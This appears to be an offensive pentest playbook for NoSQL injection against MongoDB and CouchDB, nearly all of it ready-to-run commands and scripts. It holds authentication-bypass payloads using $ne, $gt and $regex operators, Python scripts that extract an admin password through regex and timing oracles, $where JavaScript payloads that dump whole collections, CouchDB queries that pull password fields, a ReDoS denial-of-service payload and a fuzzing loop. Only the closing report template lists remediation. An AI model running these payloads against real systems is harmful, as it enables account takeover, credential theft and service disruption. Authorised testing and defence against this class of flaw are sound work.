# NoSQL Injection Attacks

## Overview
NoSQL injection targets applications that use NoSQL databases (MongoDB, CouchDB, Redis, Cassandra) where user input is incorporated into database queries without proper sanitization. Unlike SQL injection, NoSQL injection exploits JSON-based query operators ($ne, $gt, $regex, $where) and JavaScript evaluation contexts. This can lead to authentication bypass, data exfiltration, denial of service, and in some cases server-side JavaScript execution. This playbook focuses primarily on MongoDB injection with additional coverage for CouchDB.

## Prerequisites

```bash
# Tools and setup needed
curl --version
ffuf -V
python3 --version
pip install requests pymongo
nuclei -version
httpx -version
# NoSQLMap (optional)
git clone https://github.com/codingo/NoSQLMap.git /opt/nosqlmap 2>/dev/null
```

---

## Phase 1: Identify NoSQL-Backed Endpoints

```bash
# Detect NoSQL databases from error messages and headers

# Trigger error responses with malformed input
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$invalid":"op"},"password":"test"}' | \
  tee /workspace/output/TARGET_nosql_detect.txt

# Check for MongoDB-specific error messages
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"query":{"$where":"invalid"}}' | \
  grep -iE "MongoError\|BSON\|ObjectId\|mongoose\|CastError\|ValidationError" | \
  tee -a /workspace/output/TARGET_nosql_detect.txt

# Test URL-encoded operator injection
curl -s "https://TARGET/api/user?id[$ne]=1" | \
  tee -a /workspace/output/TARGET_nosql_detect.txt

# Check for exposed MongoDB/CouchDB admin interfaces
for path in /_utils /admin /db/_all_dbs /_all_dbs /_config; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET:5984$path" 2>/dev/null)
  echo "CouchDB $path -> $STATUS" | tee -a /workspace/output/TARGET_nosql_detect.txt
done

for port in 27017 27018 28017; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "http://TARGET:$port/" -m 5 2>/dev/null)
  echo "MongoDB port $port -> $STATUS" | tee -a /workspace/output/TARGET_nosql_detect.txt
done

# Look for ObjectId patterns in URLs and responses (24 hex chars)
curl -s "https://TARGET/api/items" | \
  grep -oE '[0-9a-f]{24}' | head -10 | \
  tee -a /workspace/output/TARGET_nosql_detect.txt

# Nuclei detection scan
nuclei -u "https://TARGET" \
  -tags nosql,mongodb \
  -o /workspace/output/TARGET_nuclei_nosql.txt
```

---

## Phase 2: Authentication Bypass with Operator Injection

```bash
# MongoDB query operator injection to bypass login

# Basic $ne (not equal) bypass — matches any username/password that is NOT empty
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":""},"password":{"$ne":""}}' | \
  tee /workspace/output/TARGET_nosql_auth_bypass.txt

# $gt (greater than) bypass — matches strings greater than empty
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

# Target specific user (admin) with any password
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":""}}' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

# $regex bypass — match any password
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$regex":".*"}}' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

# $exists bypass — field exists with any value
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$exists":true},"password":{"$exists":true}}' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

# URL-encoded parameter injection (GET/POST form data)
curl -s -X POST "https://TARGET/login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'username[$ne]=x&password[$ne]=x' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

curl -s "https://TARGET/login?username[\$ne]=x&password[\$ne]=x" | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt

# $in operator — match from a list
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$in":["admin","root","administrator"]},"password":{"$ne":""}}' | \
  tee -a /workspace/output/TARGET_nosql_auth_bypass.txt
```

---

## Phase 3: Data Extraction with $regex

```bash
# Extract data character by character using $regex operator
# This works when we can observe different responses for match vs no-match

# Extract admin password character by character
python3 << 'PYEOF' | tee /workspace/output/TARGET_nosql_regex_extract.txt
import requests
import string
import json

target = "https://TARGET/api/login"
charset = string.ascii_lowercase + string.digits + string.ascii_uppercase + "!@#$%^&*"
known = ""
headers = {"Content-Type": "application/json"}

print("[*] Extracting admin password via $regex...")

for position in range(32):
    found = False
    for char in charset:
        # Escape regex special characters
        escaped = char
        if char in r'\.^$*+?{}[]|()':
            escaped = '\\' + char
        
        payload = {
            "username": "admin",
            "password": {"$regex": f"^{known}{escaped}"}
        }
        
        try:
            r = requests.post(target, json=payload, headers=headers, timeout=10, verify=False)
            # Adjust success condition based on application response
            if r.status_code == 200 and "success" in r.text.lower():
                known += char
                print(f"[+] Found: {known}")
                found = True
                break
        except:
            continue
    
    if not found:
        print(f"[*] Extraction complete: {known}")
        break

print(f"[*] Final extracted value: {known}")
PYEOF

# Extract usernames using $regex enumeration
python3 << 'PYEOF' | tee /workspace/output/TARGET_nosql_user_enum.txt
import requests
import string

target = "https://TARGET/api/login"
charset = string.ascii_lowercase + string.digits + "_.-"
headers = {"Content-Type": "application/json"}

print("[*] Enumerating usernames via $regex...")

for start_char in charset:
    payload = {
        "username": {"$regex": f"^{start_char}"},
        "password": {"$ne": ""}
    }
    try:
        r = requests.post(target, json=payload, headers=headers, timeout=10, verify=False)
        if r.status_code == 200 and "success" in r.text.lower():
            print(f"[+] Username starting with '{start_char}' exists")
    except:
        continue
PYEOF
```

---

## Phase 4: Blind NoSQL Injection via Timing

```bash
# Use $where with JavaScript execution to create timing-based oracle

# Time-based detection: if condition true, sleep; else return immediately
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"$where":"sleep(5000)"}' \
  -w "\nTime: %{time_total}\n" | \
  tee /workspace/output/TARGET_nosql_blind.txt

# Conditional timing payload
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"$where":"if(this.username==\"admin\"){sleep(5000)}else{return false}"}' \
  -w "\nTime: %{time_total}\n" | \
  tee -a /workspace/output/TARGET_nosql_blind.txt

# Extract data via timing
python3 << 'PYEOF' | tee /workspace/output/TARGET_nosql_blind_extract.txt
import requests
import string
import time

target = "https://TARGET/api/search"
charset = string.ascii_lowercase + string.digits
headers = {"Content-Type": "application/json"}
known = ""
delay_threshold = 4.0

print("[*] Blind extraction via $where timing...")

for position in range(32):
    found = False
    for char in charset:
        escaped = char.replace("'", "\\'")
        
        payload = {
            "$where": f"if(this.password.charAt({position})=='{escaped}'){{sleep(5000)}}else{{return false}}"
        }
        
        start = time.time()
        try:
            r = requests.post(target, json=payload, headers=headers, timeout=10, verify=False)
        except requests.Timeout:
            elapsed = 10
        else:
            elapsed = time.time() - start
        
        if elapsed > delay_threshold:
            known += char
            print(f"[+] Position {position}: '{char}' (delay: {elapsed:.2f}s) -> {known}")
            found = True
            break
    
    if not found:
        print(f"[*] Extraction complete: {known}")
        break
PYEOF

# Boolean-based blind: different response size/content for true vs false
curl -s -X POST "https://TARGET/api/users" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$regex":"^a"}}' -o /tmp/nosql_true.txt
curl -s -X POST "https://TARGET/api/users" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$regex":"^ZZZZZ_UNLIKELY"}}' -o /tmp/nosql_false.txt

TRUE_SIZE=$(wc -c < /tmp/nosql_true.txt)
FALSE_SIZE=$(wc -c < /tmp/nosql_false.txt)
echo "True response size: $TRUE_SIZE, False response size: $FALSE_SIZE" | \
  tee -a /workspace/output/TARGET_nosql_blind.txt
```

---

## Phase 5: Advanced Exploitation — $where JavaScript Injection

```bash
# $where allows arbitrary JavaScript execution in MongoDB

# Server-side JavaScript execution for data exfiltration
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"$where":"function(){var x=db.users.find().toArray();return tojson(x)}"}' | \
  tee /workspace/output/TARGET_nosql_js_exec.txt

# List all collections
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"$where":"function(){return tojson(db.getCollectionNames())}"}' | \
  tee -a /workspace/output/TARGET_nosql_js_exec.txt

# Dump specific collection
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"$where":"function(){return tojson(db.secrets.find().toArray())}"}' | \
  tee -a /workspace/output/TARGET_nosql_js_exec.txt

# CouchDB injection — design document views
curl -s "http://TARGET:5984/_all_dbs" | \
  tee /workspace/output/TARGET_couchdb_enum.txt

curl -s "http://TARGET:5984/users/_all_docs?include_docs=true" | \
  tee -a /workspace/output/TARGET_couchdb_enum.txt

# CouchDB Mango query injection
curl -s -X POST "http://TARGET:5984/users/_find" \
  -H "Content-Type: application/json" \
  -d '{"selector":{"password":{"$gt":""}},"fields":["_id","username","password"]}' | \
  tee -a /workspace/output/TARGET_couchdb_enum.txt

# NoSQL denial of service via expensive operations
# Heavy regex (ReDoS)
curl -s -X POST "https://TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$regex":"^(a+)+$"}}' \
  -w "\nTime: %{time_total}\n" | \
  tee /workspace/output/TARGET_nosql_dos.txt
```

---

## Phase 6: Automated Scanning & Fuzzing

```bash
# Fuzz all API parameters with NoSQL payloads

# Create NoSQL payload wordlist
cat > /tmp/nosql_payloads.txt << 'EOF'
{"$ne":""}
{"$gt":""}
{"$regex":".*"}
{"$exists":true}
{"$in":["admin","root"]}
{"$where":"sleep(3000)"}
{"$or":[{},{"a":"a"}]}
{"$and":[{},{"a":"a"}]}
true
{"$nin":[]}
EOF

# Test each parameter with NoSQL operators
ENDPOINTS=("/api/login" "/api/search" "/api/users" "/api/items")
PARAMS=("username" "password" "query" "filter" "id" "email")

for ep in "${ENDPOINTS[@]}"; do
  for param in "${PARAMS[@]}"; do
    while read payload; do
      RESP=$(curl -s -X POST "https://TARGET$ep" \
        -H "Content-Type: application/json" \
        -d "{\"$param\":$payload}" 2>/dev/null)
      STATUS=$(echo "$RESP" | python3 -c "import sys; print(len(sys.stdin.read()))" 2>/dev/null)
      echo "$ep | $param | $payload | size=$STATUS"
    done < /tmp/nosql_payloads.txt
  done
done | tee /workspace/output/TARGET_nosql_fuzz.txt

# NoSQLMap automated scan
cd /opt/nosqlmap && python3 nosqlmap.py --target "https://TARGET/api/login" --method POST \
  --param username --type json 2>/dev/null | tee /workspace/output/TARGET_nosqlmap.txt

# Nuclei NoSQL injection templates
nuclei -u "https://TARGET" \
  -tags nosqli \
  -o /workspace/output/TARGET_nuclei_nosqli.txt

# Summarize findings
echo "=== NoSQL Injection Summary ===" > /workspace/output/TARGET_nosql_summary.txt
echo "Auth Bypass:" >> /workspace/output/TARGET_nosql_summary.txt
grep -l "success\|token\|admin" /workspace/output/TARGET_nosql_auth_bypass.txt 2>/dev/null >> /workspace/output/TARGET_nosql_summary.txt
echo "Data Extraction:" >> /workspace/output/TARGET_nosql_summary.txt
cat /workspace/output/TARGET_nosql_regex_extract.txt 2>/dev/null | tail -3 >> /workspace/output/TARGET_nosql_summary.txt
cat /workspace/output/TARGET_nosql_summary.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: NoSQL Injection
Severity: Critical
Database: <MongoDB / CouchDB / Redis>
Entry Point: <endpoint and parameter>
Injection Type: <Operator Injection / $where JS Injection / Blind Regex>
Evidence:
  - /workspace/output/TARGET_nosql_auth_bypass.txt (authentication bypass)
  - /workspace/output/TARGET_nosql_regex_extract.txt (data extraction via $regex)
  - /workspace/output/TARGET_nosql_blind_extract.txt (blind timing extraction)
  - /workspace/output/TARGET_nosql_js_exec.txt ($where JavaScript execution)
Impact:
  - Authentication bypass — login as any user without password
  - Data exfiltration — extract credentials and sensitive records
  - Server-side JavaScript execution via $where
  - Denial of service via expensive regex operations
Remediation:
  - Use parameterized queries — never concatenate user input into queries
  - Explicitly cast input types (reject objects when strings are expected)
  - Disable server-side JavaScript execution (--noscripting in MongoDB)
  - Implement input validation rejecting $ prefix in JSON keys
  - Use MongoDB SCRAM authentication and enable access controls
  - Restrict network access to database ports
```
